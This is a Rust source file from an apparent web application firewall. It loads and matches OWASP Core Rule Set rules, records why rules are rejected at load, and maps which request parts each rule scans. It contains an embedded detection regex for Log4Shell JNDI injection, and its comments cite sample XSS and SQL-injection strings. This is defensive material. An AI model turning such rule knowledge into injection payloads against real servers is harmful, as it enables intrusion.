//! OWASP Core Rule Set (CRS) — native Rust implementation.
//!
//! Rules are loaded at runtime from the `rules/owasp-crs/` directory (YAML
//! files).  If the directory cannot be found, a minimal embedded rule set is
//! used as a fallback.
//!
//! Each rule has a `paranoia` level (1–4).  Only rules with
//! `paranoia <= defense_config.owasp_paranoia` are evaluated.
//! Default paranoia level is 1 (most permissive).
//!
//! # No silent failures
//!
//! A rule that cannot be evaluated by this engine is **never** loaded.  Both
//! the `field` and the `operator` are resolved to a concrete, implemented
//! matcher at load time; anything unresolvable is recorded in
//! [`LoadSummary`] and reported at `WARN` level on startup, and is excluded
//! from [`OWASPCheck::rule_count`].  Source-level failures (unreadable
//! directory, malformed YAML) are reported at `ERROR` level and recorded in
//! [`LoadSummary::source_errors`] — they never degrade silently into an empty
//! rule set.

use std::borrow::Cow;
use std::cell::{Cell, OnceCell, RefCell};
use std::collections::hash_map::RandomState;
use std::collections::{BTreeMap, HashMap};
use std::ffi::OsStr;
use std::fmt::{self, Write as _};
use std::hash::{BuildHasher, Hash, Hasher};
use std::mem;
use std::path::{Path, PathBuf};
use std::rc::Rc;
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, LazyLock};
use std::time::Instant;

use aho_corasick::{AhoCorasick, AhoCorasickBuilder, MatchKind};
use arc_swap::ArcSwapOption;
use regex::Regex;
use serde::Deserialize;
use tracing::{debug, error, info, warn};

use waf_common::content_type_policy;
use waf_common::{
    DetectionResult, OwaspConfig, Phase, RequestCtx, ResponseCtx, RulePack, is_form_urlencoded, split_form_args,
};

use super::body_processors;
use super::content_security::budget::CrsBodyDeadline;
use super::multipart::{self, Boundary, MultipartWindow, StrictError};
use super::{Check, ResponseCheck};
use crate::audit_log::{AuditLogSink, RuleHit, ScorePhase, ScoreVerdict};
use crate::engine::BodyWindow;

mod ascii_classes;
mod pack;

pub use pack::{
    ManifestFile, PACK_MANIFEST_FILE, PackManifest, RulePackInfo, RulePackSource, RulePackStatus, digest_pack_entries,
};

/// How many contributing rules are named in the `detail` of a score-triggered
/// block before the list is elided.
///
/// The *score* is always the full sum over every contributing rule; only the
/// rendered list is capped, so a request that trips a hundred rules cannot turn
/// one `security_events` row into a hundred-entry blob. The elision is
/// explicit in the text, never silent.
const MAX_NAMED_CONTRIBUTORS: usize = 12;

/// Sub-directory of the rule set holding `pm_from_file` wordlists.
pub(crate) const DATA_SUBDIR: &str = "data";

/// Origin label used when rules come from an in-memory YAML string.
const INLINE_ORIGIN: &str = "<inline yaml>";

/// Origin label for the compiled-in minimal rule set.
const EMBEDDED_ORIGIN: &str = "<embedded minimal pack>";

// ── Minimal embedded rules ────────────────────────────────────────────────────
// Used only when `[owasp] rule_pack = "minimal"` selects them (A10); a missing
// or broken rule pack directory is never replaced by them.

const EMBEDDED_RULES_YAML: &str = r#"
version: "1.0"
paranoia_level: 1
rules:
  - id: BUILTIN-911100
    name: Method is not allowed by policy
    category: protocol
    severity: critical
    paranoia: 1
    field: method
    operator: not_in
    value:
      - GET
      - POST
      - PUT
      - DELETE
      - PATCH
      - HEAD
      - OPTIONS
      - CONNECT
      - TRACE
    action: block

  - id: BUILTIN-920160
    name: Request body too large (>10 MB)
    category: protocol
    severity: critical
    paranoia: 1
    field: content_length
    operator: gt
    value: 10485760
    action: block

  - id: BUILTIN-944150
    name: 'Potential RCE: Log4j / Log4shell JNDI injection'
    category: java-injection
    severity: critical
    paranoia: 1
    field: all
    operator: regex
    value: '(?i)(?:\$|&dollar;?)(?:\{|&l(?:brace|cub);?)(?:[^\}]{0,15}(?:\$|&dollar;?)(?:\{|&l(?:brace|cub);?)|jndi|ctx)'
    action: block
"#;

// ── YAML schema ───────────────────────────────────────────────────────────────

#[derive(Debug, Deserialize)]
struct RuleSet {
    #[allow(dead_code)]
    #[serde(default)]
    version: String,
    #[allow(dead_code)]
    #[serde(default = "default_paranoia_level")]
    paranoia_level: u8,
    rules: Vec<YamlRule>,
}

const fn default_paranoia_level() -> u8 {
    1
}

#[derive(Debug, Deserialize)]
struct YamlRule {
    id: String,
    name: String,
    /// The upstream `SecRule` id this rule was converted from (`942100`), as
    /// emitted by `rules/tools/modsec2yaml.py`.
    ///
    /// Every generated file carries it and nothing read it until now: the
    /// engine's own `id` is the prefixed `CRS-942100`, which is the right key
    /// for our diagnostics and the wrong one for anything speaking CRS. The
    /// audit log writes `[id "942100"]` because that is the token every CRS
    /// tool chain greps for. `Option` because a hand-written rule file is not
    /// obliged to have an upstream counterpart.
    #[serde(default)]
    crs_id: Option<u32>,
    /// Attack class this rule belongs to (`sqli`, `xss`, `rce`, …), as written
    /// by the converter. Carried through to [`RuleDescriptor::category`] so the
    /// admin API can group the registry the way the rule files are organised.
    #[serde(default)]
    category: String,
    /// `ModSecurity` `severity:`, which decides how much this rule adds to the
    /// inbound anomaly score. See [`Severity`].
    #[serde(default)]
    severity: String,
    paranoia: u8,
    field: String,
    operator: String,
    value: YamlValue,
    /// `ModSecurity` `t:` chain, in declaration order, with `t:none` already
    /// applied by the converter.  Empty means "match the value exactly as the
    /// request parser produced it", which is what a `SecRule` with no `t:`
    /// (or with only `t:none`) means upstream.
    #[serde(default)]
    transform: Vec<String>,
    /// `multiMatch` in `ModSecurity`: test the operator against the value
    /// before the `t:` chain and again after every step that changed it, not
    /// only against the fully transformed value. See [`Condition::multi_match`].
    #[serde(default)]
    multi_match: bool,
    /// `!@op` in `ModSecurity`: the condition holds for a value the matcher
    /// does *not* accept.
    #[serde(default)]
    negate: bool,
    /// `capture` in `ModSecurity`: bind this condition's regex groups to
    /// `tx:0`..`tx:9` for the conditions that follow.
    #[serde(default)]
    capture: bool,
    /// Extra conditions that must *all* hold, in order, for the rule to fire
    /// (`ModSecurity` `chain`).  Empty for an ordinary single-condition rule,
    /// which keeps every pre-chain rule file valid unchanged.
    #[serde(default)]
    chain: Vec<YamlCondition>,
    action: String,
}

/// One link of a chained rule.  Same shape as the head condition minus the
/// rule-level metadata, so `field` / `operator` / `value` mean exactly what
/// they mean at the top level.
#[derive(Debug, Deserialize)]
struct YamlCondition {
    field: String,
    operator: String,
    #[serde(default)]
    value: YamlValue,
    /// This link's own `t:` chain.  `ModSecurity` does not propagate the chain
    /// starter's transformations to the links; each `SecRule` line carries its
    /// own list.
    #[serde(default)]
    transform: Vec<String>,
    /// This link's own `multiMatch`; like its `t:` chain, it belongs to the
    /// `SecRule` line that declares it.
    #[serde(default)]
    multi_match: bool,
    #[serde(default)]
    negate: bool,
    #[serde(default)]
    capture: bool,
}

#[derive(Debug, Deserialize)]
#[serde(untagged)]
enum YamlValue {
    Str(String),
    List(Vec<String>),
    Int(i64),
}

impl Default for YamlValue {
    fn default() -> Self {
        Self::Str(String::new())
    }
}

// ── Load diagnostics ──────────────────────────────────────────────────────────

/// Coarse category of a rule rejection, used to aggregate startup diagnostics
/// and to reconcile "declared" against "enforced" rule counts.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub enum RejectCategory {
    /// The rule's `field` names a request location this engine cannot read.
    UnsupportedField,
    /// The rule's `operator` is not implemented by this engine.
    UnsupportedOperator,
    /// One of the rule's `ModSecurity` `t:` transformations is not implemented
    /// by this engine, so the value the pattern was written against cannot be
    /// produced.
    UnsupportedTransformation,
    /// Field and operator are individually supported but their combination is
    /// not representable (a scalar comparison against a multi-valued
    /// collection).
    FieldOperatorMismatch,
    /// The rule's `value` has the wrong YAML type, is an invalid regex, or
    /// yields an empty pattern set.
    InvalidValue,
    /// A `pm_from_file` wordlist could not be located, read, or compiled.
    DataFile,
    /// A chained (`ModSecurity` `chain`) condition is not representable.
    Chain,
}

impl fmt::Display for RejectCategory {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        let s = match self {
            Self::UnsupportedField => "unsupported-field",
            Self::UnsupportedOperator => "unsupported-operator",
            Self::UnsupportedTransformation => "unsupported-transformation",
            Self::FieldOperatorMismatch => "field-operator-mismatch",
            Self::InvalidValue => "invalid-value",
            Self::DataFile => "data-file",
            Self::Chain => "chain-condition",
        };
        f.write_str(s)
    }
}

/// Why a rule present in the source YAML was **not** compiled into an active
/// matcher.  Rejected rules are excluded from [`OWASPCheck::rule_count`].
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum RejectReason {
    /// `field` is not one of the implemented request locations.
    UnsupportedField(String),
    /// `operator` is not one of the implemented matchers.
    UnsupportedOperator(String),
    /// A `t:` transformation this engine does not implement.
    ///
    /// The rule is dropped rather than run against a value that skipped the
    /// step: a CRS pattern is written against the *output* of its
    /// transformation chain, so evaluating it one transformation short is
    /// either a silent miss (`t:lowercase` omitted in front of an all-lowercase
    /// pattern) or a silent false positive.  Naming the transformation in the
    /// startup WARN keeps the gap visible.
    UnsupportedTransformation {
        /// Which condition declared it, e.g. `head` or `chain[1]`.
        position: String,
        /// The `ModSecurity` transformation name as written in the rule.
        name: String,
    },
    /// A scalar operator (`equals` / `not_in` / `not_in_policy` / `gt` /
    /// `lt`) was applied to a multi-valued field (`all` / `headers` /
    /// `cookies`).
    NonScalarField {
        /// The scalar operator that was requested.
        operator: String,
        /// The multi-valued field it was applied to.
        field: String,
    },
    /// `value` has the wrong YAML type for the operator.
    InvalidValueType {
        /// The operator that rejected the value.
        operator: String,
        /// Human-readable description of the expected YAML type.
        expected: &'static str,
    },
    /// `value` did not compile as a regular expression.
    InvalidRegex(String),
    /// `value` could not be given the ASCII meaning of `\b`, `\w`, `\d` and
    /// `\s` that upstream's PCRE gives it (B62). The rule is refused rather
    /// than compiled with Unicode classes: it would match other text than
    /// the rule upstream wrote, at a cost the CRS body budget is not sized
    /// for.
    AsciiClasses(String),
    /// The multi-pattern set derived from `value` is empty or would not build.
    PatternSet(String),
    /// A `pm_from_file` wordlist could not be loaded.
    DataFile {
        /// The wordlist file name as written in the rule.
        file: String,
        /// Underlying failure description.
        error: String,
    },
    /// A chained condition could not be compiled.  The whole rule is dropped:
    /// enforcing only the conditions that *did* compile would be a strictly
    /// broader rule than the one the source declares, which is how a chained
    /// CRS rule turns into a false-positive generator.
    Chain {
        /// Which link failed, e.g. `chain[1]`.
        position: String,
        /// Rendered inner reason.
        detail: String,
    },
    /// `capture` was requested on a condition whose operator produces no
    /// capture groups, so the `tx:N` bindings it promises would never exist.
    CaptureWithoutRegex {
        /// Which condition asked for it.
        position: String,
    },
    /// A condition reads `tx:N` (or expands `%{TX.N}`) that no preceding
    /// condition captures, so it can never match.
    UnresolvedCapture {
        /// Which condition reads it.
        position: String,
        /// The capture index that is not bound.
        index: u8,
    },
}

impl RejectReason {
    /// Coarse category used for aggregation and reporting.
    #[must_use]
    pub const fn category(&self) -> RejectCategory {
        match self {
            Self::UnsupportedField(_) => RejectCategory::UnsupportedField,
            Self::UnsupportedOperator(_) => RejectCategory::UnsupportedOperator,
            Self::UnsupportedTransformation { .. } => RejectCategory::UnsupportedTransformation,
            Self::NonScalarField { .. } => RejectCategory::FieldOperatorMismatch,
            Self::InvalidValueType { .. } | Self::InvalidRegex(_) | Self::AsciiClasses(_) | Self::PatternSet(_) => {
                RejectCategory::InvalidValue
            }
            Self::DataFile { .. } => RejectCategory::DataFile,
            Self::Chain { .. } | Self::CaptureWithoutRegex { .. } | Self::UnresolvedCapture { .. } => {
                RejectCategory::Chain
            }
        }
    }
}

impl fmt::Display for RejectReason {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Self::UnsupportedField(field) => {
                write!(f, "unsupported field '{field}' (no accessor implemented)")
            }
            Self::UnsupportedOperator(op) => {
                write!(f, "unsupported operator '{op}' (no matcher implemented)")
            }
            Self::UnsupportedTransformation { position, name } => write!(
                f,
                "{position}: unsupported transformation 't:{name}' (no implementation; the rule's \
                 pattern is written against its output)"
            ),
            Self::NonScalarField { operator, field } => write!(
                f,
                "operator '{operator}' needs a single-valued field but '{field}' is a collection"
            ),
            Self::InvalidValueType { operator, expected } => {
                write!(f, "operator '{operator}' requires a {expected} value")
            }
            Self::InvalidRegex(err) => write!(f, "invalid regex: {err}"),
            Self::AsciiClasses(err) => write!(f, "regex refused: {err}"),
            Self::PatternSet(err) => write!(f, "unusable pattern set: {err}"),
            Self::DataFile { file, error } => {
                write!(f, "wordlist '{file}' unavailable: {error}")
            }
            Self::Chain { position, detail } => write!(f, "{position}: {detail}"),
            Self::CaptureWithoutRegex { position } => {
                write!(f, "{position}: 'capture' needs a regex operator")
            }
            Self::UnresolvedCapture { position, index } => {
                write!(f, "{position}: reads tx:{index}, which no earlier condition captures")
            }
        }
    }
}

/// A rule that was declared in the source but is **not** enforced.
#[derive(Debug, Clone)]
pub struct RejectedRule {
    /// The rule's `id` field.
    pub rule_id: String,
    /// The file (or `<inline yaml>`) the rule was declared in.
    pub source: String,
    /// Why it was rejected.
    pub reason: RejectReason,
}

/// A whole rule source that could not be read or parsed.  Every rule it
/// declared is missing from the active set.
#[derive(Debug, Clone)]
pub struct SourceError {
    /// Path (or label) of the source.
    pub source: String,
    /// Underlying failure description.
    pub error: String,
}

/// Machine-readable account of a rule-set load.
///
/// This is the reconciliation basis for external conformance runs (`go-ftw`):
/// `attempted == compiled + rejected.len()` always holds for the sources that
/// parsed, and `source_errors` lists the sources whose rule count is unknown
/// because they never parsed.
#[derive(Debug, Clone, Default)]
pub struct LoadSummary {
    /// Rules successfully deserialised from all readable sources.
    pub attempted: usize,
    /// Rules that compiled into an enforceable matcher.
    pub compiled: usize,
    /// Rules that were declared but are not enforced, with the reason.
    pub rejected: Vec<RejectedRule>,
    /// Sources that failed to read/parse (their rules are entirely absent).
    pub source_errors: Vec<SourceError>,
    /// `true` when the minimal compiled-in rule set is loaded. Since A10 that
    /// only happens when `[owasp] rule_pack = "minimal"` selects it; the
    /// field keeps its name for the admin API.
    pub used_embedded_fallback: bool,
    /// Rules whose `severity:` was absent or not a name this engine knows.
    ///
    /// They are still enforced, scored at `critical` — the fail-closed choice,
    /// because the alternative (the lowest weight) would quietly weaken a rule
    /// that a typo made unreadable. Recorded so the typo is visible instead of
    /// being absorbed into the scoring model.
    pub severity_defaulted: Vec<String>,
    /// Rules whose `action:` was not a name this engine knows. Enforced as
    /// scoring rules (the CRS `block` semantics), and recorded for the same
    /// reason as [`Self::severity_defaulted`].
    pub action_defaulted: Vec<String>,
    /// Regex conditions whose `\b`, `\B`, `\w`, `\W`, `\d`, `\D`, `\s` or
    /// `\S` were given their ASCII meaning at load (B62).
    pub ascii_class_patterns: usize,
}

impl LoadSummary {
    /// Number of rejected rules in `category`.
    #[must_use]
    pub fn count(&self, category: RejectCategory) -> usize {
        self.rejected.iter().filter(|r| r.reason.category() == category).count()
    }

    /// Rule ids rejected in `category`, in declaration order.
    #[must_use]
    pub fn rule_ids(&self, category: RejectCategory) -> Vec<&str> {
        self.rejected
            .iter()
            .filter(|r| r.reason.category() == category)
            .map(|r| r.rule_id.as_str())
            .collect()
    }

    /// Rules dropped because their `field` is not implemented.
    #[must_use]
    pub fn rejected_field_count(&self) -> usize {
        self.count(RejectCategory::UnsupportedField)
    }

    /// Ids of the rules dropped because their `field` is not implemented.
    #[must_use]
    pub fn rejected_field_ids(&self) -> Vec<&str> {
        self.rule_ids(RejectCategory::UnsupportedField)
    }

    /// Rules dropped because their `operator` is not implemented.
    #[must_use]
    pub fn rejected_operator_count(&self) -> usize {
        self.count(RejectCategory::UnsupportedOperator)
    }

    /// Ids of the rules dropped because their `operator` is not implemented.
    #[must_use]
    pub fn rejected_operator_ids(&self) -> Vec<&str> {
        self.rule_ids(RejectCategory::UnsupportedOperator)
    }

    /// `true` when the active rule set is smaller than what the sources
    /// declared, or a source failed outright, or the embedded fallback was
    /// substituted.  Operators should treat this as "CRS coverage is not what
    /// the configuration implies".
    #[must_use]
    pub const fn is_degraded(&self) -> bool {
        !self.rejected.is_empty() || !self.source_errors.is_empty() || self.used_embedded_fallback
    }

    /// Emit the startup diagnostics for this load.
    ///
    /// Source failures are `ERROR` (a whole file's rules vanished); rejected
    /// rules are `WARN`, aggregated by reason with the full id list so an
    /// operator can see at a glance which rules are *declared but not
    /// enforced*.  A clean load logs a single `INFO` line.
    fn report(&self, origin: &str) {
        for err in &self.source_errors {
            error!(
                "OWASP CRS source '{}' failed to load ({}) — every rule it declares is NOT enforced",
                err.source, err.error
            );
        }

        if !self.severity_defaulted.is_empty() {
            warn!(
                "OWASP CRS {} rule(s) declare an unknown severity and are scored as 'critical' \
                 (fail-closed): {}",
                self.severity_defaulted.len(),
                self.severity_defaulted.join(", ")
            );
        }
        if !self.action_defaulted.is_empty() {
            warn!(
                "OWASP CRS {} rule(s) declare an unknown action and are treated as scoring rules: {}",
                self.action_defaulted.len(),
                self.action_defaulted.join(", ")
            );
        }

        if self.ascii_class_patterns > 0 {
            info!(
                "OWASP CRS {} regex condition(s) from {origin} read \\b, \\w, \\d and \\s as ASCII, as upstream's \
                 PCRE does",
                self.ascii_class_patterns
            );
        }

        if self.rejected.is_empty() {
            if self.source_errors.is_empty() {
                info!("OWASP CRS loaded {} rules from {origin}", self.compiled);
            } else {
                error!(
                    "OWASP CRS loaded {} rules from {origin} with {} unreadable source(s)",
                    self.compiled,
                    self.source_errors.len()
                );
            }
            return;
        }

        warn!(
            "OWASP CRS load summary for {origin}: {} of {} declared rules are ACTIVE — {} rejected \
             ({} unsupported-field, {} unsupported-operator, {} unsupported-transformation, \
             {} field-operator-mismatch, {} invalid-value, {} data-file, {} chain-condition), \
             {} unreadable source(s). Rejected rules are NOT enforced.",
            self.compiled,
            self.attempted,
            self.rejected.len(),
            self.count(RejectCategory::UnsupportedField),
            self.count(RejectCategory::UnsupportedOperator),
            self.count(RejectCategory::UnsupportedTransformation),
            self.count(RejectCategory::FieldOperatorMismatch),
            self.count(RejectCategory::InvalidValue),
            self.count(RejectCategory::DataFile),
            self.count(RejectCategory::Chain),
            self.source_errors.len(),
        );

        // Aggregate by (category, rendered reason) so identical causes collapse
        // into one line carrying every affected rule id.
        let mut groups: BTreeMap<(RejectCategory, String), Vec<&str>> = BTreeMap::new();
        for rejected in &self.rejected {
            groups
                .entry((rejected.reason.category(), rejected.reason.to_string()))
                .or_default()
                .push(rejected.rule_id.as_str());
        }
        for ((category, reason), ids) in groups {
            warn!(
                "OWASP CRS [{category}] {} rule(s) NOT enforced — {reason}: {}",
                ids.len(),
                ids.join(", ")
            );
        }
    }
}

// ── Request fields ────────────────────────────────────────────────────────────

/// The set of request surfaces a multi-variable CRS rule scans.
///
/// CRS rules routinely name several `ModSecurity` variables at once
/// (`REQUEST_COOKIES|ARGS_NAMES|ARGS|XML:/*`).  The engine has no union
/// operator over the single-surface fields, and collapsing every such rule
/// onto one catch-all field is what produced this check's worst false
/// positives: a rule that reads cookies and arguments would also be run
/// against every request header value, and CRS patterns are not written with
/// that in mind.  Two live examples from the shipped set:
///
/// * CRS-933150 matches the PHP function name `urlencode`, which is a
///   substring of `Content-Type: application/x-www-form-urlencoded` — every
///   ordinary HTML form POST.
/// * CRS-941130 matches `xhtml`, which is a substring of the `Accept` header
///   every browser sends.
///
/// So the surfaces are carried explicitly and only the ones the upstream rule
/// asked for are walked.
///
/// # Whole surfaces vs. collection members
///
/// Two kinds of bit live in here and the difference is the whole point of the
/// `ARGS` work:
///
/// * **Whole surfaces** ([`Self::QUERY`], [`Self::BODY`], [`Self::PATH`], the
///   header ones) hand the rule one string covering the entire surface. They
///   back the `ModSecurity` variables that really are one string —
///   `QUERY_STRING`, `REQUEST_BODY`, `REQUEST_URI`.
/// * **Collection members** ([`Self::ARGS_GET`], [`Self::ARGS_POST`], their
///   `_NAMES` counterparts, [`Self::COOKIES`], [`Self::COOKIE_NAMES`]) hand the
///   rule one value *per parameter*, which is what `ARGS` / `ARGS_NAMES` /
///   `REQUEST_COOKIES` mean upstream. A rule is evaluated once per member and
///   fires if any single member satisfies it.
///
/// Running an `ARGS` rule against the whole `a=1&b=2` string instead is not a
/// harmless approximation, it changes what the rule says: CRS-942130 asks
/// whether the two words around an `=` are identical, and in a whole query
/// string the `name=value` separator supplies that equality by itself, so
/// `?tab=tab` reads as a `1=1` tautology.
///
/// # Collection members that are not `ARGS`
///
/// [`Self::FILES`], [`Self::FILES_NAMES`] and [`Self::MULTIPART_PART_HEADERS`]
/// are collection-member surfaces too, but they come out of the
/// `multipart/form-data` parser rather than out of a urlencoded split — see
/// [`super::multipart`] for why those three cannot be approximated by `body`.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
struct Surfaces(u32);

impl Surfaces {
    const PATH: u32 = 1 << 0;
    /// `QUERY_STRING`: the whole query string, as one value.
    const QUERY: u32 = 1 << 1;
    /// `REQUEST_BODY`: the whole request body, as one value.
    ///
    /// Only the rules that name `REQUEST_BODY` upstream carry this bit. `XML:/*`
    /// used to be folded into it, which handed 154 rules every byte of every
    /// body regardless of content type; it now has surfaces of its own
    /// ([`Self::XML_TEXT`] / [`Self::XML_ATTRS`]).
    const BODY: u32 = 1 << 2;
    /// `REQUEST_COOKIES`: each cookie **value**.
    const COOKIES: u32 = 1 << 3;
    /// Every request header **value**.  Header *names* are only scanned by
    /// [`Field::Headers`], whose upstream (`REQUEST_HEADERS_NAMES`) asks for
    /// them explicitly.
    const HEADER_VALUES: u32 = 1 << 4;
    const USER_AGENT: u32 = 1 << 5;
    const REFERER: u32 = 1 << 6;
    /// `REQUEST_URI_RAW` / `REQUEST_LINE`: the URI as received, query
    /// included, before the parser percent-decodes it.
    const PATH_RAW: u32 = 1 << 7;
    /// `ARGS_GET`: each query-string parameter **value**, decoded.
    const ARGS_GET: u32 = 1 << 8;
    /// `ARGS_GET_NAMES`: each query-string parameter **name**, decoded.
    const ARGS_GET_NAMES: u32 = 1 << 9;
    /// `ARGS_POST`: each urlencoded body parameter **value**, decoded.
    const ARGS_POST: u32 = 1 << 10;
    /// `ARGS_POST_NAMES`: each urlencoded body parameter **name**, decoded.
    const ARGS_POST_NAMES: u32 = 1 << 11;
    /// `REQUEST_COOKIES_NAMES`: each cookie **name**.
    const COOKIE_NAMES: u32 = 1 << 12;
    /// `FILES`: the `filename="…"` of each `multipart/form-data` file part.
    const FILES: u32 = 1 << 13;
    /// `FILES_NAMES`: the form field name each file part was submitted under.
    const FILES_NAMES: u32 = 1 << 14;
    /// `MULTIPART_PART_HEADERS`: each header line of each part, verbatim.
    const MULTIPART_PART_HEADERS: u32 = 1 << 15;
    /// `XML:/*`: the character data of a body parsed as XML, as one value.
    const XML_TEXT: u32 = 1 << 16;
    /// `XML://@*`: each attribute value of a body parsed as XML.
    const XML_ATTRS: u32 = 1 << 17;
    /// `REQUEST_FILENAME` as the CRS XSS rules tagged `xss-perf-disable` read
    /// it: the decoded path, unless it is *plain*. Upstream rule 941010 runs
    /// `ctl:ruleRemoveTargetByTag=xss-perf-disable;REQUEST_FILENAME` when the
    /// path holds only the bytes of `@validateByteRange
    /// 20,45-47,48-57,65-90,95,97-122` (letters, digits, `-./_` and 0x14), so
    /// `/manual/document.cookie` is not an XSS payload while
    /// `/<script>` still is (B04). See [`RequestView::path_is_plain`].
    const PATH_XSS: u32 = 1 << 18;
    /// How many surface bits are declared above (bits `0..DECLARED_BITS`).
    /// Raise it together with a new bit; the assertion below fails until every
    /// declared bit has a side and a name.
    const DECLARED_BITS: u32 = 19;
    /// Every declared surface bit, whether or not a rule file can name it.
    const DECLARED: u32 = (1 << Self::DECLARED_BITS) - 1;

    /// Every `ARGS` value bit, i.e. what the bare `ARGS` variable covers.
    const ARGS: u32 = Self::ARGS_GET | Self::ARGS_POST;
    /// Every `ARGS` name bit, i.e. what `ARGS_NAMES` covers.
    const ARGS_NAMES: u32 = Self::ARGS_GET_NAMES | Self::ARGS_POST_NAMES;

    /// The surfaces read from the request head: the request line, the query
    /// string and its members, and the header fields, cookies included. Their
    /// values are a function of the head alone, which is what lets
    /// [`RuleSplit`] evaluate them once per request.
    const HEAD_SIDE: u32 = Self::PATH
        | Self::PATH_XSS
        | Self::PATH_RAW
        | Self::QUERY
        | Self::ARGS_GET
        | Self::ARGS_GET_NAMES
        | Self::COOKIES
        | Self::COOKIE_NAMES
        | Self::HEADER_VALUES
        | Self::USER_AGENT
        | Self::REFERER;
    /// The surfaces read from the request body: the body text and everything
    /// a body processor derives from it, which differ from one body window to
    /// the next.
    const BODY_SIDE: u32 = Self::BODY
        | Self::ARGS_POST
        | Self::ARGS_POST_NAMES
        | Self::FILES
        | Self::FILES_NAMES
        | Self::MULTIPART_PART_HEADERS
        | Self::XML_TEXT
        | Self::XML_ATTRS;

    /// Canonical order — also the order surface names appear in a field name.
    ///
    /// A name may stand for more than one bit (`args` is `ARGS_GET |
    /// ARGS_POST`); the aggregate spellings come first so the converter's
    /// canonicaliser prefers them and there is exactly one spelling per
    /// meaning.
    const NAMED: [(&'static str, u32); 21] = [
        ("path", Self::PATH),
        ("path_xss", Self::PATH_XSS),
        ("path_raw", Self::PATH_RAW),
        ("query", Self::QUERY),
        ("args", Self::ARGS),
        ("args_get", Self::ARGS_GET),
        ("args_post", Self::ARGS_POST),
        ("args_names", Self::ARGS_NAMES),
        ("args_get_names", Self::ARGS_GET_NAMES),
        ("args_post_names", Self::ARGS_POST_NAMES),
        ("body", Self::BODY),
        ("xml_text", Self::XML_TEXT),
        ("xml_attrs", Self::XML_ATTRS),
        ("files", Self::FILES),
        ("files_names", Self::FILES_NAMES),
        ("multipart_part_headers", Self::MULTIPART_PART_HEADERS),
        ("cookies", Self::COOKIES),
        ("cookies_names", Self::COOKIE_NAMES),
        ("headers", Self::HEADER_VALUES),
        ("user_agent", Self::USER_AGENT),
        ("referer", Self::REFERER),
    ];

    /// What the bare field name `all` means: the whole request.
    ///
    /// The multipart surfaces are deliberately **not** in it. `all` is the
    /// widest field the engine has and is only emitted when the upstream
    /// variable list really is the whole request; a rule that wants file names
    /// names `FILES`, and folding them into `all` would run every `all` rule
    /// against every upload's file name for free.
    const ALL: Self = Self(Self::PATH | Self::QUERY | Self::BODY | Self::COOKIES | Self::HEADER_VALUES);

    /// Every bit [`Self::NAMED`] can spell, i.e. every surface a rule file can
    /// name.
    const NAMED_BITS: u32 = {
        let mut bits = 0;
        let mut rest: &[(&str, u32)] = &Self::NAMED;
        while let [(_, mask), tail @ ..] = rest {
            bits |= *mask;
            rest = tail;
        }
        bits
    };

    const fn has(self, bit: u32) -> bool {
        self.0 & bit != 0
    }

    /// These surfaces, less those outside `sides`.
    const fn within(self, sides: Sides) -> Self {
        let mut bits = 0;
        if sides.has(Sides::HEAD) {
            bits |= Self::HEAD_SIDE;
        }
        if sides.has(Sides::BODY) {
            bits |= Self::BODY_SIDE;
        }
        Self(self.0 & bits)
    }

    /// Parse a `+`-joined surface list (`"args+cookies"`).
    ///
    /// Returns `None` for an unknown surface name or an overlapping one, so a
    /// typo — or a redundant `args+args_get` — is rejected at load time instead
    /// of quietly scanning less (or more) than the rule says.
    fn parse(name: &str) -> Option<Self> {
        let mut bits = 0u32;
        for token in name.split('+') {
            let (_, mask) = Self::NAMED.iter().find(|(n, _)| *n == token)?;
            if bits & mask != 0 {
                return None;
            }
            bits |= mask;
        }
        (bits != 0).then_some(Self(bits))
    }
}

// Every surface a rule can name is on exactly one side of the request. A new
// surface bit fails to compile here until it is given a side, so the head memo
// can never skip a body-dependent value by omission.
const _: () = assert!(
    Surfaces::HEAD_SIDE & Surfaces::BODY_SIDE == 0
        && Surfaces::HEAD_SIDE | Surfaces::BODY_SIDE == Surfaces::DECLARED
        && Surfaces::NAMED_BITS == Surfaces::DECLARED
        && Surfaces::ALL.0 & !Surfaces::DECLARED == 0,
    "every declared request surface must be on exactly one side (Surfaces::HEAD_SIDE or Surfaces::BODY_SIDE), nameable, and within Surfaces::DECLARED"
);

/// The parts of a request a field reads its values from.
///
/// [`RuleSplit`] rests on this: a rule's values from the head
/// ([`Self::HEAD`]) are the same in every evaluation of one request, those
/// from the body ([`Self::BODY`]) change with each body window, and the
/// response surfaces ([`Self::RESPONSE`]) exist only in the response phase.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
struct Sides(u8);

impl Sides {
    const HEAD: Self = Self(1);
    const BODY: Self = Self(1 << 1);
    const RESPONSE: Self = Self(1 << 2);
    /// Every part: an evaluation that is not split.
    const ALL: Self = Self(Self::HEAD.0 | Self::BODY.0 | Self::RESPONSE.0);

    const fn has(self, other: Self) -> bool {
        self.0 & other.0 != 0
    }

    const fn union(self, other: Self) -> Self {
        Self(self.0 | other.0)
    }

    /// The parts the surfaces in `s` come from.
    const fn of(s: Surfaces) -> Self {
        let mut sides = 0;
        if s.0 & Surfaces::HEAD_SIDE != 0 {
            sides |= Self::HEAD.0;
        }
        if s.0 & Surfaces::BODY_SIDE != 0 {
            sides |= Self::BODY.0;
        }
        Self(sides)
    }
}

/// Test one value read from the request head.
///
/// Every head-side value test goes through here, so the unit tests can count
/// them: the head memo exists to make that count once per request rather than
/// once per body window.
fn test_head_value<F: FnMut(&str) -> bool + ?Sized>(f: &mut F, value: &str) -> bool {
    #[cfg(test)]
    tests::HEAD_VALUE_TESTS.with(|count| count.set(count.get().saturating_add(1)));
    f(value)
}

/// The request headers a rule names one at a time (`REQUEST_HEADERS:<name>`),
/// together with whatever other surfaces the same rule lists.
///
/// # Why this is not a `Surfaces` bit
///
/// [`Surfaces`] is a bitset over a closed inventory of *places*; a header name
/// is an open set of *keys* into one place, so it cannot be a bit. Upstream
/// writes both kinds into one variable list — CRS-933110 is
/// `FILES|REQUEST_HEADERS:X-Filename|REQUEST_HEADERS:X_Filename|…` — which is
/// why the two live in one field rather than in two.
///
/// # Why the names are stored verbatim
///
/// `X-Filename`, `X_Filename` and `X.Filename` are three different headers and
/// CRS names all three. Any spelling normalisation beyond ASCII case folding
